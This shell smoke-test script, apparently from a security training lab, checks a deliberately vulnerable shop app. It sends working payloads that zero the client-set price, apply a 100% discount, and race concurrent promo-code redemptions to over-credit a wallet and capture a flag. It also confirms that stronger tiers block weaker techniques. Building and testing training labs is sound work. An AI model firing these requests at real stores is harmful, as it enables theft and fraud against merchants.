# Smoke test for lab 20 — Business Logic / Price Manipulation ("Cartflow"). Sourced by labs/smoke-test.sh.
#
# The premium Vault Pass (id `vault`, 500 credits) returns the flag on purchase; you start with 100.
#   low    — checkout trusts a client `unitPrice` → buy the vault for 0.
#   medium — server price, but an unbounded client `discountPercent` → 100% off → total 0.
#   high   — price + discount server-verified; the single-use WELCOME promo (+250) redeems with a
#            check-then-act RACE → fire concurrent /api/redeem to over-credit the wallet past 500,
#            then buy the vault honestly.
#   impossible — server-authoritative price + atomic redeem (claimed before the await) → the race is
#            closed (one redeem = +250 → 350 < 500) and no client price/discount applies → no flag.
SMOKE_CASES="low:flag medium:flag high:flag impossible:noflag"
# Negatives: a weaker technique at a stronger tier must be BLOCKED (no flag).
#   medium: the low payload (client unitPrice) is ignored → charged 500 → 402 → no flag.
#   high:   the medium payload (client discountPercent) is ignored → charged 500 → 402 → no flag.
SMOKE_NEG="medium high"

JAR="/tmp/zaplab20_jar_$$"
_flag() { grep -oE 'FLAG\{[^}]+\}' | head -1; }

_login_demo() { # base_url — fresh session (fresh wallet)
  rm -f "$JAR"
  curl -s -c "$JAR" -o /dev/null -X POST "$1/api/login" \
    -H 'content-type: application/json' --data '{"username":"demo","password":"demo123"}'
}
_post() { # base_url path json
  curl -s -b "$JAR" -X POST "$1$2" -H 'content-type: application/json' --data "$3"
}
_buy_vault() { _post "$1" /api/checkout '{"itemId":"vault","qty":1}'; }

smoke_solve() { # base_url level
  local B="$1" level="$2"
  _login_demo "$B"
  case "$level" in
    low)    _post "$B" /api/checkout '{"itemId":"vault","qty":1,"unitPrice":0}' | _flag ;;
    medium) _post "$B" /api/checkout '{"itemId":"vault","qty":1,"discountPercent":100}' | _flag ;;
    high|impossible)
            # Race the single-use WELCOME promo: fire a burst of concurrent redeems that all pass the
            # check-then-act window, over-crediting the wallet. Then buy the vault honestly.
            local i
            for i in $(seq 1 20); do
              _post "$B" /api/redeem '{"code":"WELCOME"}' >/dev/null &
            done
            wait
            _buy_vault "$B" | _flag ;;
  esac
}

smoke_block() { # base_url level — a weaker technique that MUST be blocked at this tier
  local B="$1" level="$2"
  _login_demo "$B"
  case "$level" in
    medium) _post "$B" /api/checkout '{"itemId":"vault","qty":1,"unitPrice":0}' | _flag ;;      # client price ignored
    high)   _post "$B" /api/checkout '{"itemId":"vault","qty":1,"discountPercent":100}' | _flag ;; # client discount ignored
  esac
}
